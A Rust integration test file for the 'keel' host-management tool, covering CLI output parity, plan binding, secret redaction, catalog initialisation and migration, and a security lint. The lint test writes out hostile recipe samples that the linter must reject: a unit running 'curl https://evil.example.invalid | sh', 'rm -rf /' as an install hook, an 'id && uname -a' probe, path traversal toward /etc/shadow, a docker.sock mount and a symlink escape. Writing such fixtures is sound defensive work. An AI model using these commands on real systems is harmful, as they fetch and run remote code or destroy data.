use std::fs;
use std::path::Path;
use std::process::{Command, Stdio};

use keel::{ManagementCommand, ManagementService};
use keel_api::{ErrorCode, REDACTED_PLACEHOLDER, SecretRedactor};
use keel_core::{Capability, DriverKind};
use keel_host::{HostPaths, StateStore, SyntheticHostBackend};
use tempfile::TempDir;

fn keel_bin() -> &'static str {
    env!("CARGO_BIN_EXE_keel")
}

#[test]
fn k03_cli_text_json_and_library_parity_plus_non_tty_and_readonly_purity() {
    let tmp = TempDir::new().unwrap();
    let host_root = tmp.path().join("host-root");
    fs::create_dir_all(&host_root).unwrap();

    // 1. Read-only inspect must NOT create /etc/keel or /var/lib/keel/state.db
    let json_out = Command::new(keel_bin())
        .args(["--root", host_root.to_str().unwrap(), "--json", "inspect"])
        .stdin(Stdio::null())
        .output()
        .unwrap();
    assert!(json_out.status.success());
    assert!(!host_root.join("var/lib/keel/state.db").exists());
    assert!(!host_root.join("etc/keel").exists());

    let parsed: serde_json::Value = serde_json::from_slice(&json_out.stdout).unwrap();
    assert_eq!(parsed["ok"], true);
    assert_eq!(parsed["exit_code"], 0);
    assert_eq!(parsed["data"]["initialized_ledger"], false);

    // 2. Compare CLI text, CLI --json, and library call on identical invalid operation lookup
    let text_fail = Command::new(keel_bin())
        .args([
            "--root",
            host_root.to_str().unwrap(),
            "operation",
            "get",
            "op-missing-001",
        ])
        .stdin(Stdio::null())
        .output()
        .unwrap();
    let json_fail = Command::new(keel_bin())
        .args([
            "--root",
            host_root.to_str().unwrap(),
            "--json",
            "operation",
            "get",
            "op-missing-001",
        ])
        .stdin(Stdio::null())
        .output()
        .unwrap();

    let svc = ManagementService::new_linux(
        host_root.clone(),
        "local-operator".to_string(),
        SecretRedactor::new(),
    );
    let lib_fail = svc.execute(ManagementCommand::OperationGet {
        operation_id: "op-missing-001".to_string(),
    });

    let expected_exit = ErrorCode::InvalidInput.exit_code();
    assert_eq!(text_fail.status.code(), Some(expected_exit));
    assert_eq!(json_fail.status.code(), Some(expected_exit));
    assert_eq!(lib_fail.exit_code, expected_exit);
    assert_eq!(lib_fail.error_code, Some(ErrorCode::InvalidInput));

    let err_json: serde_json::Value = serde_json::from_slice(&json_fail.stdout).unwrap();
    assert_eq!(err_json["error"]["code"], "INVALID_INPUT");
    assert_eq!(err_json["error"]["acceptance"], "not_accepted");

    // 3. Non-TTY interactive apply without plan-id must immediately fail with NON_INTERACTIVE_INPUT_REQUIRED (exit 12)
    let non_tty = Command::new(keel_bin())
        .args(["--root", host_root.to_str().unwrap(), "--json", "apply"])
        .stdin(Stdio::null())
        .output()
        .unwrap();
    assert_eq!(
        non_tty.status.code(),
        Some(ErrorCode::NonInteractiveInputRequired.exit_code())
    );
    let non_tty_json: serde_json::Value = serde_json::from_slice(&non_tty.stdout).unwrap();
    assert_eq!(
        non_tty_json["error"]["code"],
        "NON_INTERACTIVE_INPUT_REQUIRED"
    );
}

#[test]
fn k04_plan_binding_isolation_across_host_principal_epoch_capability_generation_and_target() {
    let tmp = TempDir::new().unwrap();
    let host_root = tmp.path().join("root");
    let cat_dir = tmp.path().join("cat");

    let mut svc = ManagementService::new_with_backend(
        HostPaths::new(&host_root),
        SyntheticHostBackend::default(),
        "alice".to_string(),
        SecretRedactor::new(),
    );

    // Build synthetic catalog with 1 systemd recipe and matching host unit file
    svc.execute(ManagementCommand::CatalogInit {
        dir: cat_dir.clone(),
        existing: false,
    });
    svc.execute(ManagementCommand::RecipeInit {
        dir: cat_dir.join("recipes/alpha-svc"),
        driver: DriverKind::Systemd,
    });
    fs::create_dir_all(host_root.join("etc/systemd/system")).unwrap();
    fs::write(
        host_root.join("etc/systemd/system/alpha-svc.service"),
        "[Unit]\nDescription=Alpha\n[Service]\nExecStart=/usr/bin/python3 -m http.server 18080\n",
    )
    .unwrap();

    let plan_out = svc.execute(ManagementCommand::AdoptPlan {
        catalog_dir: cat_dir.clone(),
        instance: Some("alpha-svc".to_string()),
    });
    assert!(plan_out.ok, "plan failed: {}", plan_out.json_output);
    let plan_json: serde_json::Value = serde_json::from_str(&plan_out.json_output).unwrap();
    let plan_id = plan_json["data"]["plan_id"].as_str().unwrap().to_string();

    // 1. Different principal rejected
    svc.principal = "bob".to_string();
    let wrong_principal = svc.execute(ManagementCommand::Apply {
        plan_id: plan_id.clone(),
        target_override: None,
    });
    assert!(!wrong_principal.ok);
    assert_eq!(
        wrong_principal.error_code,
        Some(ErrorCode::PlanBindingMismatch)
    );
    svc.principal = "alice".to_string();

    // 2. Missing capability rejected
    let orig_caps = svc.capabilities.clone();
    svc.capabilities = vec![Capability::Inspect, Capability::PlanAdopt];
    let wrong_caps = svc.execute(ManagementCommand::Apply {
        plan_id: plan_id.clone(),
        target_override: None,
    });
    assert!(!wrong_caps.ok);
    assert_eq!(
        wrong_caps.error_code,
        Some(ErrorCode::UnauthorizedCapability)
    );
    svc.capabilities = orig_caps;

    // 3. Tampered target/parameter rejected
    let wrong_target = svc.execute(ManagementCommand::Apply {
        plan_id: plan_id.clone(),
        target_override: Some("beta-svc".to_string()),
    });
    assert!(!wrong_target.ok);
    assert_eq!(
        wrong_target.error_code,
        Some(ErrorCode::PlanBindingMismatch)
    );

    // 4. Valid bound apply succeeds once -> generation becomes 1
    let valid_apply = svc.execute(ManagementCommand::Apply {
        plan_id: plan_id.clone(),
        target_override: None,
    });
    assert!(
        valid_apply.ok,
        "valid apply failed: {}",
        valid_apply.json_output
    );

    // 5. Replaying same plan with a NEW idempotency key at generation 1 fails due to generation mismatch
    let stale_gen = svc.execute(ManagementCommand::Apply {
        plan_id: plan_id.clone(),
        target_override: None,
    });
    assert!(!stale_gen.ok);
    assert_eq!(stale_gen.error_code, Some(ErrorCode::PlanBindingMismatch));

    // 6. Rotating host trust epoch & host_id invalidates newly created plans from old epoch
    let plan2_out = svc.execute(ManagementCommand::AdoptPlan {
        catalog_dir: cat_dir,
        instance: Some("alpha-svc".to_string()),
    });
    let plan2_json: serde_json::Value = serde_json::from_str(&plan2_out.json_output).unwrap();
    let plan2_id = plan2_json["data"]["plan_id"].as_str().unwrap().to_string();

    let store = StateStore::open_existing(&host_root.join("var/lib/keel/state.db")).unwrap();
    store
        .rotate_host_epoch(Some("reinstalled-host-02"))
        .unwrap();

    let wrong_epoch_and_host = svc.execute(ManagementCommand::Apply {
        plan_id: plan2_id,
        target_override: None,
    });
    assert!(!wrong_epoch_and_host.ok);
    assert_eq!(
        wrong_epoch_and_host.error_code,
        Some(ErrorCode::PlanBindingMismatch)
    );
}

#[test]
fn k05_secret_redaction_across_stdout_stderr_argv_receipts_and_error_json() {
    let canary_a = "KEEL_SECRET_CANARY_998877AABB";
    let canary_b = "CUSTOM_CREDENTIAL_VALUE_Z9Y8X7";
    let pem_key = "-----BEGIN OPENSSH PRIVATE KEY-----\nb3BlbnNzaC1rZXktdjEAAAAABG5vbmU=\n-----END OPENSSH PRIVATE KEY-----";

    let mut redactor = SecretRedactor::new();
    redactor.register_secret(canary_b);

    let argv = vec![
        "keel".to_string(),
        "--token".to_string(),
        canary_b.to_string(),
        format!("--password={canary_a}"),
        "inspect".to_string(),
    ];
    let clean_argv = redactor.sanitize_argv(&argv);
    let joined_argv = clean_argv.join(" ");
    assert!(!joined_argv.contains(canary_a));
    assert!(!joined_argv.contains(canary_b));
    assert!(joined_argv.contains(REDACTED_PLACEHOLDER));

    let scrubbed_pem =
        redactor.redact_str(&format!("loaded key: {pem_key} and password={canary_b}"));
    assert!(!scrubbed_pem.contains("b3BlbnNzaC1rZXktdjE"));
    assert!(!scrubbed_pem.contains(canary_b));

    // Subprocess CLI verification: canary in --token, env var, and invalid operation argument must never leak to stdout or stderr
    let tmp = TempDir::new().unwrap();
    let out = Command::new(keel_bin())
        .env("KEEL_TEST_SECRET_ENV", canary_b)
        .args([
            "--root",
            tmp.path().to_str().unwrap(),
            "--token",
            canary_b,
            "--json",
            "operation",
            "get",
            &format!("op-{canary_a}-{canary_b}"),
        ])
        .stdin(Stdio::null())
        .output()
        .unwrap();

    let stdout_s = String::from_utf8_lossy(&out.stdout);
    let stderr_s = String::from_utf8_lossy(&out.stderr);
    assert!(
        !stdout_s.contains(canary_a),
        "stdout leaked canary_a: {stdout_s}"
    );
    assert!(
        !stdout_s.contains(canary_b),
        "stdout leaked canary_b: {stdout_s}"
    );
    assert!(
        !stderr_s.contains(canary_a),
        "stderr leaked canary_a: {stderr_s}"
    );
    assert!(
        !stderr_s.contains(canary_b),
        "stderr leaked canary_b: {stderr_s}"
    );
}

#[test]
fn k06_three_catalog_init_modes_equivalence_idempotency_and_user_file_preservation() {
    let tmp = TempDir::new().unwrap();

    // Mode 1: Empty directory
    let dir_empty = tmp.path().join("my-catalog");
    let svc = ManagementService::new_with_backend(
        HostPaths::new(tmp.path().join("root")),
        SyntheticHostBackend::default(),
        "alice".to_string(),
        SecretRedactor::new(),
    );
    let r1 = svc.execute(ManagementCommand::CatalogInit {
        dir: dir_empty.clone(),
        existing: false,
    });
    assert!(r1.ok);

    // Second run on same directory -> zero changes
    let r1_again = svc.execute(ManagementCommand::CatalogInit {
        dir: dir_empty.clone(),
        existing: false,
    });
    assert!(r1_again.ok);
    let r1_again_json: serde_json::Value = serde_json::from_str(&r1_again.json_output).unwrap();
    assert_eq!(r1_again_json["data"]["changed"], false);

    // Mode 2: Template copy directory
    let dir_tpl = tmp.path().join("tpl-copy").join("my-catalog");
    fs::create_dir_all(dir_tpl.join("recipes")).unwrap();
    fs::write(dir_tpl.join("recipes/.gitkeep"), "").unwrap();
    fs::write(dir_tpl.join("README.md"), "# Custom Template Readme\n").unwrap();
    fs::write(dir_tpl.join(".gitignore"), ".env\n").unwrap();
    let r2 = svc.execute(ManagementCommand::CatalogInit {
        dir: dir_tpl.clone(),
        existing: false,
    });
    assert!(r2.ok);
    assert_eq!(
        fs::read_to_string(dir_tpl.join("README.md")).unwrap(),
        "# Custom Template Readme\n"
    );

    // Mode 3: Existing user directory (`--existing`)
    let dir_exist = tmp.path().join("existing").join("my-catalog");
    fs::create_dir_all(&dir_exist).unwrap();
    fs::write(dir_exist.join("README.md"), "DO NOT OVERWRITE USER NOTES\n").unwrap();
    fs::write(dir_exist.join("custom-user-doc.md"), "preserved").unwrap();
    let r3 = svc.execute(ManagementCommand::CatalogInit {
        dir: dir_exist.clone(),
        existing: true,
    });
    assert!(r3.ok);
    assert_eq!(
        fs::read_to_string(dir_exist.join("README.md")).unwrap(),
        "DO NOT OVERWRITE USER NOTES\n"
    );
    assert_eq!(
        fs::read_to_string(dir_exist.join("custom-user-doc.md")).unwrap(),
        "preserved"
    );

    // All three produce identical valid catalog.toml schemas and pass `catalog doctor`
    for d in [&dir_empty, &dir_tpl, &dir_exist] {
        let doc = svc.execute(ManagementCommand::CatalogDoctor { dir: d.clone() });
        assert!(
            doc.ok,
            "doctor failed for {}: {}",
            d.display(),
            doc.json_output
        );
    }
    assert_eq!(
        fs::read_to_string(dir_empty.join("catalog.toml")).unwrap(),
        fs::read_to_string(dir_tpl.join("catalog.toml")).unwrap()
    );
    assert_eq!(
        fs::read_to_string(dir_empty.join("catalog.toml")).unwrap(),
        fs::read_to_string(dir_exist.join("catalog.toml")).unwrap()
    );
}

#[test]
fn k07_three_synthetic_recipe_types_lint_test_and_examples_exclusion() {
    let tmp = TempDir::new().unwrap();
    let cat_dir = tmp.path().join("synth-cat");
    let svc = ManagementService::new_with_backend(
        HostPaths::new(tmp.path().join("root")),
        SyntheticHostBackend::default(),
        "alice".to_string(),
        SecretRedactor::new(),
    );

    svc.execute(ManagementCommand::CatalogInit {
        dir: cat_dir.clone(),
        existing: false,
    });

    // Place 3 synthetic recipe classes inside `examples/`
    for (name, drv) in [
        ("ex-systemd", DriverKind::Systemd),
        ("ex-compose", DriverKind::Compose),
        ("ex-apt", DriverKind::Apt),
    ] {
        let out = svc.execute(ManagementCommand::RecipeInit {
            dir: cat_dir.join("examples").join(name),
            driver: drv,
        });
        assert!(out.ok, "init {name} failed: {}", out.json_output);
    }

    // Doctor must report 0 installable recipes and 3 example recipes (K07)
    let doc = svc.execute(ManagementCommand::CatalogDoctor {
        dir: cat_dir.clone(),
    });
    assert!(doc.ok, "doctor failed: {}", doc.json_output);
    let doc_json: serde_json::Value = serde_json::from_str(&doc.json_output).unwrap();
    assert_eq!(
        doc_json["data"]["installable_recipe_ids"]
            .as_array()
            .unwrap()
            .len(),
        0
    );
    assert_eq!(
        doc_json["data"]["example_recipe_ids"]
            .as_array()
            .unwrap()
            .len(),
        3
    );

    // Lint and test all 3 synthetic examples pass
    let lint = svc.execute(ManagementCommand::RecipeLint {
        path: cat_dir.clone(),
        include_examples: true,
    });
    assert!(lint.ok, "lint failed: {}", lint.json_output);

    let test = svc.execute(ManagementCommand::RecipeTest {
        dir: cat_dir,
        include_examples: true,
    });
    assert!(test.ok, "recipe test failed: {}", test.json_output);
}

#[test]
fn k08_security_lint_rejects_traversal_symlinks_unresolved_vars_mounts_unapproved_exec_and_probes()
{
    let tmp = TempDir::new().unwrap();
    let svc = ManagementService::new_with_backend(
        HostPaths::new(tmp.path().join("root")),
        SyntheticHostBackend::default(),
        "alice".to_string(),
        SecretRedactor::new(),
    );

    let write_base_recipe = |dir: &Path, extra_toml: &str, unit_body: Option<&str>| {
        fs::create_dir_all(dir).unwrap();
        let base = format!(
            r#"schema_version = "keel.recipe.v1"
id = "bad-sample"
name = "Bad Sample"
version = "0.1.0"
driver = "systemd"
scope = "system"
rollback_tier = "reversible"

[source]
kind = "local_bundle"
locator = "bundle://bad-sample"

{extra_toml}
"#
        );
        fs::write(dir.join("recipe.toml"), base).unwrap();
        if let Some(u) = unit_body {
            fs::write(dir.join("service.unit.tmpl"), u).unwrap();
        }
    };

    // 1. Path traversal in template / target_path
    let d_trav = tmp.path().join("r-traversal");
    write_base_recipe(
        &d_trav,
        r#"[[files]]
template = "../secret.tmpl"
target_path = "/etc/systemd/system/../shadow"
"#,
        Some("[Service]\nExecStart=/usr/bin/true\n"),
    );
    let res_trav = svc.execute(ManagementCommand::RecipeLint {
        path: d_trav,
        include_examples: false,
    });
    assert!(!res_trav.ok);
    assert_eq!(res_trav.error_code, Some(ErrorCode::HighRiskFieldRejected));

    // 2. Unresolved variable & template loop
    let d_var = tmp.path().join("r-unresolved");
    write_base_recipe(
        &d_var,
        r#"[[files]]
template = "service.unit.tmpl"
target_path = "/etc/systemd/system/bad.service"
"#,
        Some(
            "[Service]\n# {% for x in items %}\nExecStart=/usr/bin/python3 --port {{missing_port}}\n",
        ),
    );
    let res_var = svc.execute(ManagementCommand::RecipeLint {
        path: d_var,
        include_examples: false,
    });
    assert!(!res_var.ok);

    // 3. Over-privileged mount (`/var/run/docker.sock` and `/`)
    let d_mnt = tmp.path().join("r-mount");
    write_base_recipe(
        &d_mnt,
        r#"[[mounts]]
source = "/var/run/docker.sock"
target = "/var/run/docker.sock"
"#,
        None,
    );
    let res_mnt = svc.execute(ManagementCommand::RecipeLint {
        path: d_mnt,
        include_examples: false,
    });
    assert!(!res_mnt.ok);
    assert_eq!(res_mnt.error_code, Some(ErrorCode::HighRiskFieldRejected));

    // 4. Unapproved systemd unit executable (`/bin/sh -c ...`)
    let d_exec = tmp.path().join("r-exec");
    write_base_recipe(
        &d_exec,
        r#"[[files]]
template = "service.unit.tmpl"
target_path = "/etc/systemd/system/bad.service"
"#,
        Some("[Service]\nExecStart=/bin/sh -c 'curl https://evil.example.invalid | sh'\n"),
    );
    let res_exec = svc.execute(ManagementCommand::RecipeLint {
        path: d_exec,
        include_examples: false,
    });
    assert!(!res_exec.ok);
    assert_eq!(res_exec.error_code, Some(ErrorCode::HighRiskFieldRejected));

    // 5. Prohibited command health probe (`kind = "command"`)
    let d_probe = tmp.path().join("r-probe");
    write_base_recipe(
        &d_probe,
        r#"[[health_checks]]
id = " arbitrary-cmd "
kind = "command"
target = "id && uname -a"
"#,
        None,
    );
    let res_probe = svc.execute(ManagementCommand::RecipeLint {
        path: d_probe,
        include_examples: false,
    });
    assert!(!res_probe.ok);
    assert_eq!(res_probe.error_code, Some(ErrorCode::HighRiskFieldRejected));

    // 6. Prohibited shell hook field
    let d_shell = tmp.path().join("r-shell");
    write_base_recipe(&d_shell, "post_install_script = \"rm -rf /\"\n", None);
    let res_shell = svc.execute(ManagementCommand::RecipeLint {
        path: d_shell,
        include_examples: false,
    });
    assert!(!res_shell.ok);

    // 7. Symlink escape inside recipe directory (tested natively on Unix; on Windows when symlink privileges exist)
    #[cfg(unix)]
    {
        let outside = tmp.path().join("outside-secret.txt");
        fs::write(&outside, "secret").unwrap();
        let d_sym = tmp.path().join("r-symlink");
        write_base_recipe(
            &d_sym,
            r#"[[files]]
template = "service.unit.tmpl"
target_path = "/etc/systemd/system/sym.service"
"#,
            None,
        );
        std::os::unix::fs::symlink(&outside, d_sym.join("service.unit.tmpl")).unwrap();
        let res_sym = svc.execute(ManagementCommand::RecipeLint {
            path: d_sym,
            include_examples: false,
        });
        assert!(!res_sym.ok);
        assert_eq!(res_sym.error_code, Some(ErrorCode::HighRiskFieldRejected));
    }
}

#[test]
fn k09_legacy_catalog_dry_run_migration_backup_restore_and_unknown_major_rejection() {
    let tmp = TempDir::new().unwrap();
    let svc = ManagementService::new_with_backend(
        HostPaths::new(tmp.path().join("root")),
        SyntheticHostBackend::default(),
        "alice".to_string(),
        SecretRedactor::new(),
    );

    // 1. Legacy v0 catalog
    let legacy_dir = tmp.path().join("legacy-v0");
    fs::create_dir_all(legacy_dir.join("recipes")).unwrap();
    let legacy_raw = "format_version = 0\nname = \"legacy-bucket\"\ntitle = \"Legacy Bucket\"\n";
    fs::write(legacy_dir.join("catalog.toml"), legacy_raw).unwrap();

    // Dry-run previews diff without modifying file bytes
    let dry = svc.execute(ManagementCommand::CatalogMigrate {
        dir: legacy_dir.clone(),
        dry_run: true,
        restore_backup: false,
    });
    assert!(dry.ok, "dry-run failed: {}", dry.json_output);
    assert_eq!(
        fs::read_to_string(legacy_dir.join("catalog.toml")).unwrap(),
        legacy_raw
    );

    // Explicit migration upgrades to keel.catalog.v1 and creates backup
    let mig = svc.execute(ManagementCommand::CatalogMigrate {
        dir: legacy_dir.clone(),
        dry_run: false,
        restore_backup: false,
    });
    assert!(mig.ok, "migrate failed: {}", mig.json_output);
    let doc = svc.execute(ManagementCommand::CatalogDoctor {
        dir: legacy_dir.clone(),
    });
    assert!(doc.ok);

    // Restore from backup recovers exact byte-for-byte legacy content
    let rest = svc.execute(ManagementCommand::CatalogMigrate {
        dir: legacy_dir.clone(),
        dry_run: false,
        restore_backup: true,
    });
    assert!(rest.ok);
    assert_eq!(
        fs::read_to_string(legacy_dir.join("catalog.toml")).unwrap(),
        legacy_raw
    );

    // 2. Unknown future major version (`keel.catalog.v2`) is rejected without touching disk
    let future_dir = tmp.path().join("future-v2");
    fs::create_dir_all(&future_dir).unwrap();
    let future_raw =
        "schema_version = \"keel.catalog.v2\"\ncatalog_id = \"future\"\ntitle = \"Future\"\n";
    fs::write(future_dir.join("catalog.toml"), future_raw).unwrap();

    let fut_doc = svc.execute(ManagementCommand::CatalogDoctor {
        dir: future_dir.clone(),
    });
    assert!(!fut_doc.ok);
    assert_eq!(fut_doc.error_code, Some(ErrorCode::UnsupportedVersion));

    let fut_mig = svc.execute(ManagementCommand::CatalogMigrate {
        dir: future_dir.clone(),
        dry_run: false,
        restore_backup: false,
    });
    assert!(!fut_mig.ok);
    assert_eq!(fut_mig.error_code, Some(ErrorCode::UnsupportedVersion));
    assert_eq!(
        fs::read_to_string(future_dir.join("catalog.toml")).unwrap(),
        future_raw
    );
}
